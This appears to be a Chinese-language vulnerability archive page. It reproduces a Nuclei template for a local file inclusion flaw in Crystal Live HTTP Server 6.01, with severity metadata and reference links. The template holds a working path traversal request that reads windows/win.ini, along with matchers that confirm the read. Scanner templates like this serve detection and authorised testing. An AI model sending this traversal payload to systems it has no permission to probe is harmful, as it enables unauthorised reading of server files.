---
title: 'crystal-live-server-lfi: Crystal Live HTTP Server 6.01 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Crystal Live HTTP Server 6.01
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/crystal-live-server-lfi.yaml
biupoc_url: https://poc.biu.life/ti/jBhHMn4hNB05COKiZFssGRGnB6VIo7mOIqzG8oN4jXe3qfcs-lJshxtdPaTcApI6JpgLQnSe1NPklJoIm8lZjigIcd1tYzhaUbQpXEBKp2fnCxz-zW5zs3XA2w
references:
- https://pentest-tools.com/vulnerabilities-exploits/crystal-live-http-server-601-local-file-inclusion_25844
- https://www.exploit-db.com/exploits/47666
- https://s4e.io/tools/crystal-live-http-server-local-file-inclusion
- https://github.com/projectdiscovery/nuclei-templates/commits?after=64cd216ab51a60826ebbc41af8887c73415cb3b6+34
---

# crystal-live-server-lfi: Crystal Live HTTP Server 6.01 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jBhHMn4hNB05COKiZFssGRGnB6VIo7mOIqzG8oN4jXe3qfcs-lJshxtdPaTcApI6JpgLQnSe1NPklJoIm8lZjigIcd1tYzhaUbQpXEBKp2fnCxz-zW5zs3XA2w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Crystal Live HTTP Server 6.01
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Crystal Live HTTP Server 6.01 is vulnerable to local file inclusion.

## PoC

```yaml
id: crystal-live-server-lfi

info:
  name: Crystal Live HTTP Server 6.01 - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: Crystal Live HTTP Server 6.01 is vulnerable to local file inclusion.
  reference:
    - https://cxsecurity.com/issue/WLB-2019110127
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-23
  metadata:
    max-request: 1
  tags: lfi,crystal,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/../../../../../../../../../../../../windows/win.ini"

    matchers:
      - type: word
        part: body
        words:
          - "bit app support"
          - "fonts"
          - "extensions"
        condition: and
# digest: 490a00463044022010ddc7a4d5f38a0a1b10c45e8b43994af8294bf2a77d1988a604606e46d82d8d022078fbeefa2eaa2a6d36280d39febb8e91c8e10f7bf8685a567e64f65de2a262b3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_crystal-live-server-lfi-crystal-live-http-server-6-01-local-file-inclusion.yaml`](../../pocs/2025/2025_crystal-live-server-lfi-crystal-live-http-server-6-01-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/crystal-live-server-lfi.yaml
- https://pentest-tools.com/vulnerabilities-exploits/crystal-live-http-server-601-local-file-inclusion_25844
- https://www.exploit-db.com/exploits/47666
- https://s4e.io/tools/crystal-live-http-server-local-file-inclusion
- https://github.com/projectdiscovery/nuclei-templates/commits?after=64cd216ab51a60826ebbc41af8887c73415cb3b6+34
